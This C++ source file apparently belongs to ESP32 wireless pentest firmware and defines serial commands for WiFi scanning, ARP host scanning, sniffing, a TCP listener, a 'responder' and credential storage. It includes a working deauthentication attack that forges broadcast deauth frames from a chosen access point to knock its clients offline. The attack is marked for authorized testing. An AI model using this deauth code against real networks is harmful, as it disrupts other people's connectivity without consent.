#include "wifi_commands.h"
#include "core/wifi/webInterface.h"
#include "core/wifi/wifi_common.h" //to return MAC addr
#include "esp_netif.h"
#include "esp_netif_net_stack.h"
#include "esp_wifi.h"
#include "modules/wifi/responder.h"
#include "modules/wifi/sniffer.h"
#include "modules/wifi/tcp_utils.h"
#include "modules/wifi/wifi_atks.h"
#include <globals.h>
#include <modules/ethernet/ARPScanner.h>

uint32_t scanCallback(cmd *c) {
  Command cmd(c);
  (void)cmd;
  wifi_mode_t prevMode = WiFi.getMode();
  if (prevMode == WIFI_MODE_NULL)
    WiFi.mode(WIFI_STA);
  serialDevice->println("Escaneando redes WiFi...");
  int n = WiFi.scanNetworks();
  if (n <= 0) {
    serialDevice->println("Nenhuma rede encontrada.");
  } else {
    serialDevice->printf("%d redes:\n", n);
    for (int i = 0; i < n; i++) {
      serialDevice->printf("%2d) %-32s %s ch%-3d %4ddBm %s\n", i + 1,
                           WiFi.SSID(i).c_str(), WiFi.BSSIDstr(i).c_str(),
                           WiFi.channel(i), WiFi.RSSI(i),
                           WiFi.encryptionType(i) == WIFI_AUTH_OPEN ? "OPEN"
                                                                    : "ENC");
    }
  }
  WiFi.scanDelete();
  return true;
}

// Parses "aa:bb:cc:dd:ee:ff" (or without colons) into 6 bytes.
static bool parseMacStr(const String &s, uint8_t out[6]) {
  int vals[6];
  if (sscanf(s.c_str(), "%x:%x:%x:%x:%x:%x", &vals[0], &vals[1], &vals[2],
             &vals[3], &vals[4], &vals[5]) != 6 &&
      sscanf(s.c_str(), "%2x%2x%2x%2x%2x%2x", &vals[0], &vals[1], &vals[2],
             &vals[3], &vals[4], &vals[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++) {
    if (vals[i] < 0 || vals[i] > 0xFF)
      return false;
    out[i] = (uint8_t)vals[i];
  }
  return true;
}

// Headless deauth: `deauth <bssid> <channel> [count]`. Broadcasts deauth frames
// forged from the given AP on the given channel. For authorized testing only.
uint32_t deauthCallback(cmd *c) {
  Command cmd(c);
  uint8_t bssid[6];
  String bssidStr = cmd.getArgument("bssid").getValue();
  bssidStr.trim();
  if (!parseMacStr(bssidStr, bssid)) {
    serialDevice->println("ERROR: BSSID invalido (use aa:bb:cc:dd:ee:ff)");
    return false;
  }
  int channel = cmd.getArgument("channel").getValue().toInt();
  if (channel < 1 || channel > 14) {
    serialDevice->println("ERROR: canal fora de 1-14");
    return false;
  }
  int count = cmd.getArgument("count").getValue().toInt();
  if (count <= 0 || count > 10000)
    count = 100;

  // esp_wifi_80211_tx on the AP interface needs WiFi started in an AP mode.
  wifi_mode_t mode = WiFi.getMode();
  if (mode != WIFI_MODE_AP && mode != WIFI_MODE_APSTA)
    WiFi.mode(WIFI_AP);

  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  vTaskDelay(20 / portTICK_PERIOD_MS);

  // Build a broadcast deauth frame forged from the target AP.
  memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
  const uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  memcpy(&deauth_frame[4], broadcast, 6); // destination = all clients
  memcpy(&deauth_frame[10], bssid, 6);    // source = AP
  memcpy(&deauth_frame[16], bssid, 6);    // BSSID = AP

  serialDevice->printf("Enviando %d deauth no canal %d...\n", count, channel);
  for (int i = 0; i < count; i++) {
    esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame, sizeof(deauth_frame_default),
                      false);
    vTaskDelay(1 / portTICK_PERIOD_MS);
  }
  serialDevice->println("Deauth concluido.");
  return true;
}

uint32_t wifiCallback(cmd *c) {
  Command cmd(c);
  AdvancedLogger &logger = AdvancedLogger::getInstance();
  Argument statusArg = cmd.getArgument("status");
  String status = statusArg.getValue();
  status.trim();

  Argument ssidArg = cmd.getArgument("ssid");
  String ssid = ssidArg.getValue();
  ssid.trim();

  Argument pwdArg = cmd.getArgument("pwd");
  String pwd = pwdArg.getValue();
  pwd.trim();

  // Validações de segurança
  if (ssid.length() > 32) {
    logger.warning(LogModule::WIFI, "SSID too long: %d characters",
                   ssid.length());
    serialDevice->println("ERROR: SSID muito longo");
    return false;
  }

  if (pwd.length() > 64) {
    logger.warning(LogModule::WIFI, "Password too long: %d characters",
                   pwd.length());
    serialDevice->println("ERROR: Senha muito longa");
    return false;
  }

  logger.info(LogModule::WIFI, "WiFi command: status=%s, ssid=%s",
              status.c_str(), ssid.c_str());

  if (status == "off") {
    wifiDisconnect();
    return true;
  } else if (status == "on") {
    if (wifiConnected) {
      serialDevice->println("Wifi already connected");
      return true;
    }
    if (wifiConnecttoKnownNet())
      return true;
    wifiDisconnect();
    return _setupAP();

  } else if (status == "add" && ssid != "" && pwd != "") {
    willyConfig.addWifiCredential(ssid, pwd);
    return true;
  } else {
    serialDevice->println(
        "Invalid status: " + status +
        "\n"
        "Possible commands: \n"
        "-> wifi off (Disconnects Wifi)\n"
        "-> wifi on  (Connects to a known Wifi network. if there's no known "
        "network, starts in AP Mode)\n"
        "-> wifi add SSID Password (adds a network to the list)");
    return false;
  }
}

uint32_t webuiCallback(cmd *c) {
  Command cmd(c);

  Argument arg = cmd.getArgument("noAp");
  bool noAp = arg.isSet();

  serialDevice->println(String("Starting Web UI ") + !noAp ? "AP" : "STA");
  serialDevice->println("Press ESC to quit");
  startWebUi(!noAp); // MEMO: will quit when check(EscPress)

  return true;
}

uint32_t scanHostsCallback(cmd *c) {
  esp_netif_t *esp_netinterface =
      esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
  if (esp_netinterface == nullptr) {
    Serial.println(
        "Failed to get netif handle\nTry connecting to a network first");
    return false;
  }

  ARPScanner{esp_netinterface};

  return true;
}

uint32_t snifferCallback(cmd *c) {
  sniffer_setup();

  return true;
}

uint32_t listenTCPCallback(cmd *c) {
  if (!wifiConnected) {
    Serial.println("Connect to a WiFi first.");
    return false;
  }

  Command cmd(c);
  Argument portArg = cmd.getArgument("port");
  String portStr = portArg.getValue();
  portStr.trim();

  int port = portStr.toInt();
  if (port <= 0 || port > 65535) {
    port = 23; // Default Telnet port
  }

  listenTcpPort(port);

  return true;
}

uint32_t responderCallback(cmd *c) {
  if (!wifiConnected) {
    Serial.println("Connect to a WiFi first.");
    return false;
  }

  responder();

  return true;
}

void createWifiCommands(SimpleCLI *cli) {
  Command webuiCmd = cli->addCommand("webui", webuiCallback);
  webuiCmd.addFlagArg("noAp");

  Command wifiCmd = cli->addCommand("wifi", wifiCallback);
  wifiCmd.addPosArg("status");
  wifiCmd.addPosArg("ssid", "");
  wifiCmd.addPosArg("pwd", "");

#if !defined(LITE_VERSION)

  Command scanCmd = cli->addCommand("scan", scanCallback);

  Command deauthCmd = cli->addCommand("deauth", deauthCallback);
  deauthCmd.addPosArg("bssid");
  deauthCmd.addPosArg("channel");
  deauthCmd.addPosArg("count", "100");

  Command ScanHostsCmd = cli->addCommand("arp", scanHostsCallback);

  Command listenTCPCmd = cli->addCommand("listen", listenTCPCallback);
  listenTCPCmd.addPosArg("port", "23");
  // open via Serial

  Command snifferCmd = cli->addCommand(
      "sniffer", snifferCallback); // TODO: be able to exit from it from Serial

#endif
  Command responderCmd = cli->addCommand("responder", responderCallback);
}
